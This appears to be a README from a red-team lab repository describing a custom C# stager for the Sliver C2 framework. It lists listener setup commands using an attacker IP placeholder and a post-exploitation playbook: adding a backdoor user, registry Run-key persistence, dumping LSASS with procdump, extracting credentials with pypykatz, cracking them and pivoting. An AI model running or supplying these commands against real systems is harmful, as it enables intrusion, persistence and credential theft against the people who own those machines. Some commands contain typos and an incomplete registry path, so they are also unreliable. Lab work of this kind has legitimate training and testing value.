# Custom Sliver stager

Made in C# with the source located [here](https://github.com/nakmuaycactus/LabOps/blob/main/Stager-PoC/stager.cs).

Diagram to illustrate how the stager works with [Sliver C2](https://github.com/BishopFox/sliver):

![image](https://github.com/nakmuaycactus/LabOps/assets/46239981/31f146a6-1e2f-4acb-9163-6b314573f2b6)

# Working with Sliver stagers

Found [this blog](https://dominicbreuker.com/post/learning_sliver_c2_06_stagers/) and [the Sliver docs](https://github.com/BishopFox/sliver/wiki/Stagers#custom-stagers) to have pretty good explanations. Otherwise, here are some commands to get it set up:

- `Profiles new –http <attacker IP> –format shellcode –arch amd64 win64`
- `Stage-listener –url http://<attacker IP>:80 –profile win64`

# Example command playbook

Can simply use the `execute` feature from Sliver, but it is recommended to use the [Sliver armory](https://github.com/BishopFox/sliver/wiki/Armory) too. 

- `Net user /add figglebottom 1337password`
- Execute malware and copy itself to `%appdata%`, e.g., `C:\Users\ansible\AppData\Roaming`
- Registry auto-start persistence: `REG ADD HKEY_CURRENT_USER\SOFTWARE\Microsoft\CurrentVersion\Run /v 1 /d "C:\Users\ansible\AppData\Roaming”`
  - Could use the Sliver `registry` command for the same purpose.
- Conduct basic discovery with commands like `ipconfig`, `arp -a`, and `whoami /all`.
- Find LSASS Process ID (PID): `Tasklist /FI “IMAGENAME eq lsass.exe"`
- Utilise `procdump` within Sliver to dump the LSASS process (and store to [Sliver loot](https://github.com/BishopFox/sliver/wiki/Loot) with `-X`).
- Download the dump file using [Sliver loot](https://github.com/BishopFox/sliver/wiki/Loot) to analyse it.
- Employ [Pypykatz](https://github.com/skelsec/pypykatz) to inspect LSASS offline: `Pypykatz lsa minidump cool.dmp`
- Crack creds from LSASS dump
- Attempt to pivot with credentials
- etc etc